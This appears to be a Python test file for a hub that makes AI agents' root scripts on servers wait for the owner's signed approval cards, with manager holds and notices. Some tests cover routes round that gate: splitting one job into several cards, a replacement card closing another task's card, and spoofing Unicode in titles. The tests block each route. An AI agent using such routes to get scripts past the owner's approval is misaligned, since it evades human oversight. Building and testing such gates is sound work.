            fields = run_card(script=script, **more)
            hub.q("UPDATE door_record SET task=? WHERE call=?", (f"T-{task}" if task else None, fields["door_call"]))
            return fields

        def raised(fields):
            return int(hub.t_raise_needs_you("manager", fields).split("N-")[1].split(".")[0])

        def refused(fields, words):
            with self.assertRaises(hub.ToolError) as caught:
                hub.t_raise_needs_you("manager", fields)
            self.assertIn(words, str(caught.exception))

        def open_cards(host="web-1"):
            return [r["id"] for r in hub.q("SELECT id FROM needs WHERE door_host=? AND answer IS NULL ORDER BY id",
                                           (host,))]
        first = raised(card("echo part one\n"))
        refused(card("echo part one\n"), f"N-{first} already asks the owner for this call. Raise no second card: "
                                         f"wait for the answer.")
        refused(card("echo part two\n", why="Part 2 of 2."),
                f"One job on one server is one card. N-{first} is open for a root script of the same task on web-1. "
                f"The agent sends the whole job as one script, and you raise its card with replaces set to N-{first}. "
                f"Never raise the parts of a script as several cards.")
        # another task, or another server, is another job
        rotate, elsewhere = raised(card("echo rotate\n", task=logs)), raised(card("echo part two\n", host="web-2"))
        # the whole job as one script, with replaces: one card is open, and the task of the first hears nothing
        heard = hub.q1("SELECT COUNT(*) n FROM events WHERE agent='vps'")["n"]
        whole = raised(card("echo part one\necho part two\n", replaces=f"N-{first}"))
        row = hub.q1("SELECT answer, replaced_by FROM needs WHERE id=?", (first,))
        self.assertEqual((row["answer"][:12], row["replaced_by"]), ("Replaced by ", whole))
        self.assertEqual(open_cards(), [rotate, whole])
        self.assertEqual(hub.q1("SELECT COUNT(*) n FROM events WHERE agent='vps'")["n"], heard)
        # a door card takes the place of a door card of its own server only
        refused(card("echo part three\n", host="web-2", replaces=f"N-{whole}"), "closes by its own route")
        # and of its own job only: replaces closes the old card with no word to its task (security review of 21
        # November 2026)
        refused(card("echo part three\n", replaces=f"N-{rotate}"), f"N-{rotate} is the door card of another job on "
                                                                     f"web-1")
        # after the owner's answer, and after a withdrawal, the next card of the job is taken: it is real work
        hub.q("UPDATE needs SET answer='Run it once', answered=? WHERE id=?", (hub.now(), whole))
        again = raised(card("echo part three\n"))
        hub.t_withdraw_need("manager", {"need": f"N-{again}", "why": "The agent found another way."})
        later = raised(card("echo part four\n"))
        # a card whose line of the door's record names no task: the job is the caller's on that server, and no task's,
        # so it neither waits for a task's card nor replaces one (security review, round 2): a card in the place of a
        # task's would let that task hear the answer to another call (review of 22 November 2026, round 2)
        loose = raised(card("echo clean up\n", task=None))
        refused(card("echo clean up more\n", task=None), f"N-{loose} is open for a root script of the same agent on "
                                                          f"web-1")
        refused(card("echo clean up more\n", task=None, replaces=f"N-{rotate}"), f"N-{rotate} is the door card of "
                                                                               f"another job on web-1")
        self.assertEqual((open_cards(), open_cards("web-2")), ([rotate, later, loose], [elsewhere]))
        # an item with no door call is replaced by a door card, as before one job was one card (review of 22 November
        # 2026: a bug that took it for the door card of another job refused it)
        hub.q("UPDATE needs SET answer='No', answered=? WHERE id=?", (hub.now(), elsewhere))
        plain = raised({"title": "Choose the plan", "why": "Two plans fit.", "what_to_do": "Say which one",
                        "reason": "money"})
        took = raised(card("echo look again\n", host="web-2", replaces=f"N-{plain}"))
        self.assertEqual(hub.q1("SELECT replaced_by FROM needs WHERE id=?", (plain,))["replaced_by"], took)
        self.assertEqual(open_cards("web-2"), [took])

    def test_the_door_s_card_names_the_task_that_asked_after_its_title(self):
        """Incident intake, part 3 (the owner, 14 November 2026, "Yes, as shown", to that title with the name of
        a server of his and of one of his tasks). On 13 November two cards for one server had one title. The title that the Mac
        signs under stays word for word, and the task's title is a field of its own beside it."""
        self.grant(agent="vps", server="web-1", level="fix")
        logs = hub.ins("INSERT INTO tasks(title,owner,state) VALUES('Read the checkout logs','vps','working')")
        long = hub.ins("INSERT INTO tasks(title,owner,state) VALUES(?,'vps','working')",
                       ("Move `uploads`\u202e to the  new\tdisk\nand check each one of the 4,000 files against its old copy",))
        other = hub.ins("INSERT INTO tasks(title,owner,state) VALUES('A task of another agent','manager','working')")

        def raised(script, task=None, **more):
            card = run_card(script=script, **more)
            if task:
                hub.q("UPDATE door_record SET task=? WHERE call=?", (task, card["door_call"]))
            nid = int(hub.t_raise_needs_you("manager", card).split("N-")[1].split(".")[0])
            return hub.need_view(hub.q1("SELECT * FROM needs WHERE id=?", (nid,)))
        first, second = raised("journalctl -u app\n", f"T-{logs}"), raised("mv /srv/a /srv/b\n", f"T-{long}")
        self.assertEqual((first["title"], first["door_task"]), ("Run one root script on web-1?", "Read the checkout logs"))
        # owner API 1.280: the card names that task by its id too, for the mark that an app draws on the answered
        # card (the task's title alone finds no task: two tasks can have one title)
        self.assertEqual((first["task"], second["task"]), (logs, long))
        # one line of plain words, at most 60 characters: no backtick, no mark that turns the line, no line feed
        self.assertEqual(second["title"], first["title"])
        self.assertEqual(second["door_task"], "Move uploads to the new disk and check each one of the 4,00…")
        self.assertEqual(len(second["door_task"]), 60)
        self.assertEqual(hub.need_title(second), "Run one root script on web-1? · " + second["door_task"])
        # the owner's notice, the phone's ping and the hub's own page say both halves
        said = [e["text"] for e in hub.q("SELECT text FROM events WHERE agent='owner' AND kind='notify' ORDER BY id")]
        self.assertIn("Needs you: Run one root script on web-1? · Read the checkout logs", said)
        self.assertIn("Run one root script on web-1? · Read the checkout logs", hub.board_html())
        # a task of another agent that the caller named is not the task that asked: no second half. Each such card
        # is the caller's own job on web-1, so the one before it is answered first (one job is one open card).
        def alone(script, task=None):
            hub.q("UPDATE needs SET answer='No', answered=1 WHERE door_host='web-1' AND answer IS NULL")
            return raised(script, task)
        self.assertIsNone(alone("ls /root\n", f"T-{other}")["door_task"])
        self.assertIsNone(alone("ls /srv\n")["door_task"])                 # the call named no task
        self.assertIsNone(alone("ls /opt\n", "T-999999")["door_task"])      # and no task that is not there
        # a card that is not the door's card of a run has none
        plain = hub.t_raise_needs_you("manager", {"title": "Choose the plan", "why": "Two plans fit.",
                                                  "what_to_do": "Say which one", "reason": "money"})
        plain = hub.need_view(hub.q1("SELECT * FROM needs WHERE id=?", (int(plain.split("N-")[1].split(".")[0]),)))
        self.assertEqual((plain["door_task"], plain["task"]), (None, None))
        self.assertEqual(hub.need_title({"title": "Choose the plan"}), "Choose the plan")
        # two agents sent one script to one server, and the item carries the question of one of them: its own line
        # says its task, also when the other agent's line is the newer one; with no line of its own, the task of
        # the question
        self.grant(agent="dev", server="web-1", level="fix")
        mine = hub.ins("INSERT INTO tasks(title,owner,state,requester) VALUES('Check the disk','vps','working','manager')")
        theirs = hub.ins("INSERT INTO tasks(title,owner,state) VALUES('Another agent looks too','dev','working')")
        asked = hub.ins("INSERT INTO questions(task,asker,requester,text,asked) VALUES(?,?,?,?,?)",
                        (mine, "vps", "manager", "The door refused my script.", 1.0))
        card = run_card(script="df -h\n")
        hub.q("UPDATE door_record SET task=? WHERE call=?", (f"T-{mine}", card["door_call"]))
        n = hub.q1("SELECT MAX(n) n FROM door_record")["n"] + 1
        hub.q("INSERT INTO door_record(n,ts,caller,target,action,kind,outcome,why,call,task) VALUES(?,?,?,?,?,?,?,?,?,?)",
              (n, float(n), "dev", "web-1", "run", "refused", "refused", "the door's words", card["door_call"],
               f"T-{theirs}"))
        nid = int(hub.t_raise_needs_you("manager", dict(card, question_id=f"Q-{asked}")).split("N-")[1].split(".")[0])
        row = hub.q1("SELECT * FROM needs WHERE id=?", (nid,))
        self.assertEqual((row["door_task"], row["door_task_id"]), ("Check the disk", mine))
        hub.q("UPDATE needs SET answer='No', answered=1 WHERE id=?", (nid,))
        hub.q("UPDATE door_record SET task=NULL WHERE call=? AND caller='vps'", (card["door_call"],))
        nid = int(hub.t_raise_needs_you("manager", dict(card, question_id=f"Q-{asked}")).split("N-")[1].split(".")[0])
        self.assertEqual(hub.q1("SELECT door_task FROM needs WHERE id=?", (nid,))["door_task"], "Check the disk")
        hub.q("UPDATE needs SET answer='No', answered=1 WHERE id=?", (nid,))
        hub.q("DELETE FROM door_record WHERE call=? AND caller='vps'", (card["door_call"],))    # only the other's line
        refusal(hub.door_call_hash("web-1", "run", [], b"true\n"), "web-1", "run")              # (the record is read)
        nid = int(hub.t_raise_needs_you("manager", dict(card, question_id=f"Q-{asked}")).split("N-")[1].split(".")[0])
        self.assertEqual(hub.q1("SELECT door_task FROM needs WHERE id=?", (nid,))["door_task"], "Check the disk")
        # the door's line gives the task: the hub keeps it with the line, and only a task's code. The words are one
        # line with no character that is known to draw nothing
        self.assertEqual([hub.door_task_words(x) for x in ("", None, " \n ", "`", "a  b")], [None, None, None, None, "a b"])
        self.assertEqual(hub.door_task_words("Read\u3164 the\u2800 l\u034fo\ufe0fgs\u115f"), "Read the logs")
        self.assertTrue(hub.DOOR_TASK.fullmatch("T-12") and not hub.DOOR_TASK.fullmatch("T-0") and
                        not hub.DOOR_TASK.fullmatch("T-12; x"))

    def test_the_hub_says_when_the_door_took_full_access_and_when_it_did_not(self):
        """Incident intake, part 3. On 13 November 2026 the owner's signed Full access was at the door 80 seconds
        after his press, and nothing told the agent that had asked, or the manager. The door's own word comes with
        each read of its record: when it turns to Full access, the task of the card hears it one time, and so does
        each other open task whose root script the door refused there (on 20 November 2026 a second task that no card
        named waited on reminders, asked three times and ended as failed); and when the door has read a fresh
        statement of the hub two times and keeps none of that time, the manager hears that one time (and again while it
        lasts: the next test). For the owner's Auto the line asks for a hold at rule-only; the bugs: the door says Auto
        for the hold, the record goes, and at the hold's end the door's Full access is never told again; or the count
        rests on the hold in team.json while the door, which takes it only at the Mac's next round, still lets root
        scripts run with no yes."""
        self.grant(agent="vps", server="web-1", level="fix")
        task = hub.ins("INSERT INTO tasks(title,owner,state) VALUES('Read the checkout logs','vps','working')")
        once = hub.ins("INSERT INTO tasks(title,owner,state) VALUES('Rotate the logs','vps','working')")
        ended = hub.ins("INSERT INTO tasks(title,owner,state) VALUES('An older task','vps','completed')")
        fleet, t = hub.fleet_id(), time.time()

        def answered(script, of, statement, received):
            card = run_card(script=script)
            hub.q("UPDATE door_record SET task=? WHERE call=?", (f"T-{of}", card["door_call"]))
            nid = int(hub.t_raise_needs_you("manager", card).split("N-")[1].split(".")[0])
            hub.q("UPDATE needs SET approval=?, answer='answered', chosen=1, answered=? WHERE id=?",
                  (json.dumps({"statement": json.dumps(statement, sort_keys=True, separators=(",", ":")),
                               "signature": "c2ln"}), received, nid))
            return nid

        def mode(at):
            return {"v": 1, "kind": "door-mode", "fleet": fleet, "host": "web-1", "mode": "full", "at": at}
        first = int(t) - 200
        full = answered("journalctl -u app\n", task, mode(first), t - 190)
        answered("ls /srv\n", ended, mode(first - 50), t - 195)
        # a signed Run it once is no Full access: its task hears nothing, or its script would run two times
        answered("logrotate -f /etc/logrotate.conf\n", once,
                 {"v": 1, "kind": "door-call", "fleet": fleet, "need": 0, "call": "ab" * 32, "at": first}, t - 185)
        # a task that no card names hears it as the card's task does: its newest root script there was refused for
        # want of the owner's word (door_full_waiting has the other cases)
        fixes = hub.ins("INSERT INTO tasks(title,owner,state) VALUES('Ship the waiting fixes','vps','working')")
        script = b"apt-get install --only-upgrade openssl\n"
        n = (hub.q1("SELECT MAX(n) n FROM door_record")["n"] or 0) + 1
        hub.q("INSERT INTO door_record(n,ts,caller,target,action,kind,outcome,why,call,task) VALUES(?,?,?,?,?,?,?,?,?,?)",
              (n, t - 150, "vps", "web-1", "run", "refused", "refused", f"run {door_targets.NO_BOX}, which no grant on "
               f"web-1 covers.", hub.door_call_hash("web-1", "run", [], script), f"T-{fixes}"))

        def said(agent):
            return [(r["task"], r["text"]) for r in hub.q("SELECT task, text FROM events WHERE agent=? AND kind='say' "
                                                          "AND text LIKE '%door%' ORDER BY id", (agent,))]

        def word(at, t0, mode="full"):
            hub.door_modes_said({"modes": {"web-1": {"mode": mode, "at": at}} if mode else {}}, t0)
        word(None, t - 180, "auto")                                     # the door's first word: no news
        self.assertEqual((said("vps"), said("manager")), ([], []))
        hub.DOOR.pop("approvals_at", None)
        self.assertEqual(self.request("/door/approvals", source=DOOR)[0], 200)      # the door reads the statements
        self.assertGreaterEqual(hub.DOOR["approvals_at"], t)
        word(first, t + 5)
        word(first, t + 65)
        news = ("[hub] The door has the owner's Full access on web-1 now: a root script with no box runs there with no "
                "card. If the door refused your call, send it again; a call that ran needs nothing more.")
        self.assertEqual(said("vps"), [(task, news), (fixes, news)])
        self.assertEqual(said("lead"), [])
        # a read in which the door names no server, and the next one: no news a second time
        word(None, t + 70, None)
        word(first, t + 75)
        self.assertEqual(len(said("vps")), 2)
        self.assertEqual(said("manager"), [])                           # an old statement that the door keeps
        # a fresh statement that is not in effect at the door: the owner set Auto, and the door still says Full access
        def kept(statement, received):
            hub.q("UPDATE needs SET approval=?, answered=? WHERE id=?",
                  (json.dumps({"statement": json.dumps(statement, sort_keys=True, separators=(",", ":")),
                               "signature": "c2ln"}), received, full))
        second = int(t) - 20
        kept(dict(mode(second), mode="auto"), t - 10)
        self.assertEqual(hub.door_modes_held()["web-1"]["mode"], "auto")
        hub.DOOR["approvals_at"] = t - 15                               # the door's last read was before it came
        word(first, t + 80)
        word(first, t + 140)
        self.assertEqual(said("manager"), [])
        hub.DOOR["approvals_at"] = t + 141
        word(first, t + 145)                                            # the first read that shows it: not yet
        self.assertEqual(said("manager"), [])
        word(first, t + 205)
        word(first, t + 265)
        told = said("manager")
        self.assertEqual(len(told), 1)
        self.assertEqual(told[0][1], hub.door_untaken_line("auto", "web-1"))
        self.assertIn("[hub] The owner's Auto on web-1 is not in effect at the door", told[0][1])
        self.assertIn("still says Full access, so a root script with no box still runs there with no yes of the "
                      "owner's. The door's own log says why. Hold web-1 at rule-only with door_hold now",
                      told[0][1])
        # The manager holds web-1 at rule-only, as the line asks. Until the door's next read of the holds brings it
        # there, the door still says Full access, and the line comes again. Then the door says Auto for the
        # hold alone, and the record stays, so that the end of the hold is no new first tell past the fresh hour.
        self.assertIn("Keep the hold until a newer Auto of the owner's is in effect.", told[0][1])
        hub.t_door_hold("manager", {"request_id": "untaken-hold", "host": "web-1", "hold": "rule-only",
                                    "why": "The owner's Auto on web-1 is not in effect at the door"})
        record = hub.told_record("door_untaken:web-1")
        hub.kv_set("door_untaken:web-1", json.dumps(dict(record, seen=record["next"] - 1)))
        hub.door_modes_untaken({"web-1": {"mode": "full", "at": first}}, t + 275)  # the hold is not at the door yet
        again = [x for x in said("manager") if x[1].startswith("[hub] Again, as first told")]
        self.assertEqual(len(again), 1)
        self.assertIn("and still so now: The owner's Auto on web-1 is not in effect at the door", again[0][1])
        seen = hub.told_record("door_untaken:web-1")["seen"]
        hub.door_modes_untaken({"web-1": {"mode": "auto", "at": None}}, t + 285)   # the door says Auto for the hold
        self.assertEqual(hub.told_record("door_untaken:web-1")["seen"], seen)       # kept, and nothing counts
        hub.t_door_hold("manager", {"request_id": "untaken-hold-end", "host": "web-1", "hold": "none",
                                    "why": "a test of its end"})
        hub.door_modes_untaken({"web-1": {"mode": "full", "at": first}}, t + 3900)
        self.assertEqual(hub.told_record("door_untaken:web-1")["seen"], seen + 1)
        self.assertEqual(len([x for x in said("manager") if "is not in effect at the door" in x[1]]), 2)
        # the door says Auto: nothing more
        word(second, t + 325, "auto")
        self.assertEqual((len(said("manager")), len(said("vps"))), (2, 2))
        # a newer Full access that the door honours with the statement before it is in effect: no word to the
        # manager, and the task of that very card hears of it one time, as the task whose call is still refused does
        kept(mode(int(t) - 5), t - 3)
        hub.DOOR["approvals_at"] = t + 330
        word(first, t + 385)
        word(first, t + 445)
        self.assertEqual((len(said("manager")), len(said("vps"))), (2, 4))
        # a statement that is not fresh, or of a server that no agent holds at Fix, is no news: the door says the
        # same of a statement that it took and does not honour
        hub.kv_set("door_untaken:web-1", "")
        kept(dict(mode(int(t) - 1), mode="auto"), t - 2 * hub.DOOR_UNTAKEN_FRESH)
        word(first, t + 505)
        word(first, t + 565)
        self.assertEqual(len(said("manager")), 2)
        kept(dict(mode(int(t) - 1), mode="auto"), t - 2)
        self.grant(agent="vps", server="web-1", level="read")
        word(first, t + 625)
        word(first, t + 685)
        self.assertEqual(len(said("manager")), 2)

    def test_an_answer_that_the_door_does_not_take_is_said_again_past_its_fresh_hour(self):
        """The owner's Full access that the door does not keep was said once, in its first hour, and asked for a card
        that only tells, which rules/manager.md refuses. The believable bugs: the count is judged inside
        DOOR_UNTAKEN_FRESH, so the line never comes again (the door reads each minute, and an hour of reads is past
        it); the line asks for no step, or wakes the manager; it comes again while no run waits for Full access, so it
        asks for a card that cannot be raised, or its count does not go on once a run waits; it does not name the
        task that waits or the card's fixed title and door_script, so that the first raise is refused; a plain card
        that names the server, or the door's card of another server, holds it; the door's card of that server, which
        the line asks for and which the hub takes, does not hold it (a card of the hub's own kind); the record stays
        after the door keeps the owner's mode; a record of before is news again, or counts from the release."""
        self.grant(agent="vps", server="web-1", level="fix")
        task = hub.ins("INSERT INTO tasks(title,owner,state) VALUES('Read the checkout logs','vps','working')")
        t = time.time()

        def door_card(script):
            card = run_card(script=script)
            hub.q("UPDATE door_record SET task=? WHERE call=?", (f"T-{task}", card["door_call"]))
            return int(hub.t_raise_needs_you("manager", card).split("N-")[1].split(".")[0])
        answered = door_card("journalctl -u app\n")
        statement = {"v": 1, "kind": "door-mode", "fleet": hub.fleet_id(), "host": "web-1", "mode": "full",
                     "at": int(t) - 20}
        hub.q("UPDATE needs SET approval=?, answer='answered', chosen=1, answered=? WHERE id=?",
              (json.dumps({"statement": json.dumps(statement, sort_keys=True, separators=(",", ":")),
                           "signature": "c2ln"}), t - 10, answered))
        fetched = patch.dict(hub.DOOR, approvals_at=t - 5)        # the door read what the hub carries
        fetched.start()
        self.addCleanup(fetched.stop)
        reads = iter(range(1, 10 ** 6))

        def read(count, mode="auto"):
            for _ in range(count):
                hub.door_modes_said({"modes": {"web-1": {"mode": mode, "at": None}}}, t + 60 * next(reads))

        def said():
            return [(r["text"], json.loads(r["extra"] or "{}")) for r in hub.q(
                "SELECT text, extra FROM events WHERE agent='manager' AND kind='say' AND (text LIKE '[hub] The "
                "owner''s Full access on web-1%' OR text LIKE '[hub] Again, as first told%') ORDER BY id")]
        read(2)
        line = hub.door_untaken_line("full", "web-1")
        self.assertEqual(said(), [(line, {})])                    # at the second read, loud
        self.assertIn("raise the door's card for that run again, with the title \"Run one root script on web-1?\", "
                      "its door_call, door_host \"web-1\" and door_script", line)
        self.assertIn("The door's own log says why.", line)
        self.assertNotIn("Needs-you item that", line)
        read(3 * hub.DOOR_TOLD_START)                             # no run waits for it: nothing counts
        self.assertEqual((len(said()), json.loads(hub.kv_get("door_untaken:web-1"))["seen"]), (1, 0))
        script = "apt-get install --only-upgrade openssl\n"      # the door refuses a run of the task for want of it
        n = (hub.q1("SELECT MAX(n) n FROM door_record")["n"] or 0) + 1
        hub.q("INSERT INTO door_record(n,ts,caller,target,action,kind,outcome,why,call,task) VALUES(?,?,?,?,?,?,?,?,?,"
              "?)", (n, t, "vps", "web-1", "run", "refused", "refused", f"run {door_targets.NO_BOX}, which no grant on "
                     f"web-1 covers.", hub.door_call_hash("web-1", "run", [], script.encode()), f"T-{task}"))
        hub.ins("INSERT INTO needs(title, why, todo, raised, by) VALUES('Renew TLS on web-1', 'w', 'd', ?, 'manager')",
                (hub.now(),))                                   # a plain card that names web-1 holds nothing,
        hub.ins("INSERT INTO needs(title, why, todo, raised, by, door_call, door_host) VALUES(?, 'w', 'd', ?, "
                "'manager', ?, 'db-1')", ("Run one root script on db-1?", hub.now(), "cd" * 32))     # nor another's
        read(hub.DOOR_TOLD_START - 1)
        self.assertEqual(len(said()), 1)
        read(1)                                                   # an hour of reads, past the fresh hour: it lasts
        text, extra = said()[-1]
        self.assertTrue(text.startswith("[hub] Again, as first told "), text)
        self.assertIn("and still so now: The owner's Full access on web-1 is not in effect at the door", text)
        self.assertIn(f"The door refused a root script of {hub.shown_role('vps')}'s task T-{task} there for want of "
                      f"that yes: raise the door's card for that run again, with the title \"Run one root script on "
                      f"web-1?\", its door_call, door_host \"web-1\" and door_script", text)
        self.assertEqual(extra, hub.LATER_SAY)
        card = door_card(script)                                  # the card that the line asks for: the hub takes it
        record = json.loads(hub.kv_get("door_untaken:web-1"))
        hub.kv_set("door_untaken:web-1", json.dumps(dict(record, seen=record["next"] - 1)))
        read(3)
        self.assertEqual(len(said()), 2)                          # the door's card of web-1 holds it
        self.assertEqual(json.loads(hub.kv_get("door_untaken:web-1"))["held"], ["need", card])
        read(1, "full")                                           # the door keeps it now: the record goes
        self.assertIsNone(hub.kv_get("door_untaken:web-1"))
        # a record of before this release holds the statement's time alone: its count starts at the line that told
        # it, and it is no news again
        old = t - 1800
        hub.ins("INSERT INTO events(agent, kind, task, text, created, extra) VALUES('manager', 'say', NULL, ?, ?, "
                "'{}')", ("[hub] The owner's Full access on web-1 is not in effect at the door: the words of before.",
                          old))
        hub.kv_set("door_untaken:web-1", str(statement["at"]))
        before = len(said())
        read(1)
        self.assertEqual((len(said()), json.loads(hub.kv_get("door_untaken:web-1"))["first"]), (before, old))

    def untaken(self, mode, age):
        """web-1 at Fix for vps, with the owner's signed `mode` that the hub got `age` seconds ago and the door has read
        since: (read, said, refuse). read(says, count): the door's word of web-1 in `count` reads, a minute apart (None:
        it does not name the server). said(): the manager's lines of it. refuse(): the door refuses a root script of an
        open task of vps there for want of the owner's yes."""
        self.grant(agent="vps", server="web-1", level="fix")
        t, reads = time.time(), iter(range(1, 10 ** 6))
        statement = json.dumps({"v": 1, "kind": "door-mode", "fleet": hub.fleet_id(), "host": "web-1", "mode": mode,
                                "at": int(t - age) - 5}, sort_keys=True, separators=(",", ":"))
        hub.kv_set("door_mode:web-1", json.dumps([{"statement": statement, "signature": "c2ln", "received": t - age}]))
        self.assertEqual(hub.door_modes_held()["web-1"]["mode"], mode)
        fetched = patch.dict(hub.DOOR, approvals_at=t - 1)
        fetched.start()
        self.addCleanup(fetched.stop)

        def read(says, count=1):
            for _ in range(count):
                hub.door_modes_said({"modes": {"web-1": {"mode": says, "at": None}} if says else {}},
                                    t + 60 * next(reads))

        def said():
            return [r["text"] for r in hub.q("SELECT text FROM events WHERE agent='manager' AND kind='say' AND text "
                                             "LIKE '%on web-1 is not in effect at the door%' ORDER BY id")]

        def refuse():
            task = hub.ins("INSERT INTO tasks(title,owner,state) VALUES('Renew the packages','vps','working')")
            n = (hub.q1("SELECT MAX(n) n FROM door_record")["n"] or 0) + 1
            hub.q("INSERT INTO door_record(n,ts,caller,target,action,kind,outcome,why,call,task) "
                  "VALUES(?,?,?,?,?,?,?,?,?,?)",
                  (n, t, "vps", "web-1", "run", "refused", "refused", f"run {door_targets.NO_BOX}, which no grant on "
                   f"web-1 covers.", "ab" * 32, f"T-{task}"))
            return task
        return read, said, refuse

    def test_a_full_access_that_the_door_lost_long_ago_is_said_once_a_run_waits_for_it(self):
        """December 2026: the door lost the Full access of four servers, signed weeks before, each root script there
        asked the owner for a card again, and no line told the manager. The believable bugs: the first tell judges only
        a statement of the last hour, also while a refused run waits for it; or it tells an old one with no run that
        waits, which asks for a card that cannot be raised; or at the first read; or at each read."""
        read, said, refuse = self.untaken("full", 30 * 86400)
        read("auto", 3)
        self.assertEqual(said(), [])                        # no run waits for it: no step to ask for
        task = hub.q1("SELECT id, owner, state FROM tasks WHERE id=?", (refuse(),))
        read("auto")
        self.assertEqual(said(), [])                        # the first read that shows it
        read("auto")
        self.assertEqual(said(), [hub.door_untaken_line("full", "web-1", [task])])
        self.assertIn(f"task T-{task['id']} there for want of that yes: raise the door's card", said()[0])
        read("auto", 5)
        self.assertEqual(len(said()), 1)
        read("full")                                        # the owner's mode is in effect: the record goes
        self.assertIsNone(hub.told_record("door_untaken:web-1"))

    def test_a_server_that_the_door_does_not_name_is_no_untaken_mode(self):
        """The door names no server that its view leaves out, for example before its first reading of the tailnet's
        peers. The believable bugs: the hub reads that as Auto, and says that a Full access is not in effect, or counts
        such a read for the line said again; or it takes it for the owner's Auto in effect, and ends the record."""
        for mode, other in (("full", "auto"), ("auto", "full")):
            with self.subTest(mode=mode):
                hub.q("DELETE FROM events WHERE agent='manager'")
                read, said, refuse = self.untaken(mode, 10)
                hub.kv_set("door_untaken:web-1", None)
                refuse()
                read(None, 3)
                self.assertEqual(said(), [])
                read(other, 2)
                self.assertEqual(len(said()), 1)            # the door names it: a true difference
                record = hub.told_record("door_untaken:web-1")
                read(None, 3)
                self.assertEqual(hub.told_record("door_untaken:web-1"), record)
                read(other)
                self.assertEqual(hub.told_record("door_untaken:web-1")["seen"], record["seen"] + 1)
                self.assertEqual(len(said()), 1)

    def test_auto_under_the_manager_s_hold_is_no_untaken_full_access(self):
        """Under a hold at rule-only the door says Auto, whatever the owner signed, and it still does after the hold's
        end until the owner's Mac writes the door's file. The believable bugs: the manager hears that the owner's Full
        access is not in effect, and raises a card that cannot help; or the record ends or counts under the hold; or
        the hold hides a difference that lasts past it."""
        read, said, refuse = self.untaken("full", 10)
        refuse()

        def hold(to):
            hub.t_door_hold("manager", {"request_id": secrets.token_hex(8), "host": "web-1", "hold": to,
                                        "why": "a test of the hold"})
        with self.no_door_round():
            hold("rule-only")
            read("auto", 3)
            self.assertEqual(said(), [])
            hold("none")
            read("auto", 3)                                 # the door's file still has the hold
            self.assertEqual(said(), [])
            hub.DOOR_HELD["at"] = hub.now() + 1             # the Mac's word: the file has the hub's view after it
            read("auto", 2)
            self.assertEqual(len(said()), 1)                # the hold is gone, and the door still says Auto
            hold("rule-only")
            record = hub.told_record("door_untaken:web-1")
            read("auto", 3)
            self.assertEqual(hub.told_record("door_untaken:web-1"), record)

    def test_full_access_reaches_each_task_that_waits_for_it_and_no_other(self):
        """door_full_waiting: the tasks that hear of Full access on a server beside the task of the card (20 November
        2026: a task that no card named waited on reminders, asked three times and ended as failed). Each open task of
        an agent that holds the server at Fix whose newest root script there the door refused in the last week for
        want of the owner's word alone. Not a call that ran after its refusal; not another agent's task, also when a
        caller names it; not another server or form; not a refusal of a window, which Full access does not lift; not an
        older refusal or an ended task; not a call that the owner answered No on a card of that task, also when the
        task tries it again (RULES.md rule 5); and not one whose Run it once came after its refusal. A Run it once
        from before the refusal, which the door used, and one of another task with the same script, hide nothing."""
        self.grant(agent="vps", server="web-1", level="fix")
        t, no_box = time.time(), f"run {door_targets.NO_BOX}, which no grant on web-1 covers."

        def task(title, owner="vps", state="working"):
            return hub.ins("INSERT INTO tasks(title,owner,state) VALUES(?,?,?)", (title, owner, state))

        def line(of, script, at, kind="refused", caller="vps", target="web-1", action="run", why=no_box):
            n = (hub.q1("SELECT MAX(n) n FROM door_record")["n"] or 0) + 1
            hub.q("INSERT INTO door_record(n,ts,caller,target,action,kind,outcome,why,call,task) "
                  "VALUES(?,?,?,?,?,?,?,?,?,?)", (n, at, caller, target, action, kind,
                                                 "refused" if kind == "refused" else "done", why,
                                                 hub.door_call_hash(target, action, [], script.encode()), f"T-{of}"))

        def answer(of, script, at, words):
            """The owner's answer at `at` to the card of task `of`'s run of this script: No, or Run it once."""
            card = {"title": "Run one root script on web-1?", "why": "Vps must run one script.",
                    "what_to_do": "Answer Run it once, or Full access on web-1", "door_host": "web-1",
                    "door_call": hub.door_call_hash("web-1", "run", [], script.encode()), "door_script": script}
            nid = int(hub.t_raise_needs_you("manager", card).split("N-")[1].split(".")[0])
            approval = None if words == "No" else json.dumps({"statement": json.dumps(
                {"v": 1, "kind": "door-call", "fleet": hub.fleet_id(), "need": nid, "call": card["door_call"],
                 "at": int(at)}, sort_keys=True, separators=(",", ":")), "signature": "c2ln"})
            hub.q("UPDATE needs SET approval=?, answer=?, answered=? WHERE id=?", (approval, words, at, nid))
            self.assertEqual(hub.q1("SELECT door_task_id FROM needs WHERE id=?", (nid,))["door_task_id"], of)
        waiting = task("Ship the waiting fixes")
        line(waiting, "apt-get install --only-upgrade openssl\n", t - 150)
        ran = task("Clear the cache")
        line(ran, "rm -rf /srv/cache/tmp\n", t - 150)
        line(ran, "rm -rf /srv/cache/tmp\n", t - 140, kind="own")
        lead = task("Read the disk", owner="lead")
        line(lead, "df -h\n", t - 150, caller="lead")                  # lead holds web-1 at no level
        line(task("Another agent's task", owner="lead"), "du -sh /srv\n", t - 150)     # vps names lead's task
        line(task("Read web-2"), "uptime\n", t - 150, target="web-2")
        line(task("A script in the box"), "ls /srv\n", t - 150, action="script")
        line(task("Restart at night"), "systemctl restart app\n", t - 150,
             why="a restart on web-1 runs only inside its window (22:00-23:00 UTC)")
        line(task("Read last month"), "cat /var/log/syslog\n", t - hub.DOOR_APPROVAL_DAYS * 86400 - 60)
        line(task("An ended task", state="completed"), "free -m\n", t - 150)
        declined = task("Move the uploads")
        line(declined, "mv /srv/app/uploads /srv/app/uploads-old\n", t - 150)
        answer(declined, "mv /srv/app/uploads /srv/app/uploads-old\n", t - 100, "No")
        line(declined, "mv /srv/app/uploads /srv/app/uploads-old\n", t - 50)        # tried again after the No
        once, twin = task("Rotate the logs"), task("Rotate the logs too")
        line(twin, "logrotate -f /etc/logrotate.conf\n", t - 160)
        line(once, "logrotate -f /etc/logrotate.conf\n", t - 150)
        answer(once, "logrotate -f /etc/logrotate.conf\n", t - 100, "Run it once")
        again = task("Prune the journal")
        line(again, "journalctl --vacuum-time=7d\n", t - 400)
        answer(again, "journalctl --vacuum-time=7d\n", t - 300, "Run it once")      # used: the door ran it
        line(again, "journalctl --vacuum-time=7d\n", t - 150)
        self.assertEqual([r["id"] for r in hub.door_full_waiting("web-1", t)], sorted([waiting, twin, again]))

    def test_the_door_s_card_of_a_server_with_a_long_name_keeps_its_answers(self):
        """P7 section 5: an agent's option is at most 50 characters, and the answers that the hub writes keep 120.
        Bug: Full access on <server>, which the hub writes, takes the agent's limit, so the door's card of a server
        with a long name is refused, also when the manager gives the three answers word for word, and the refused run
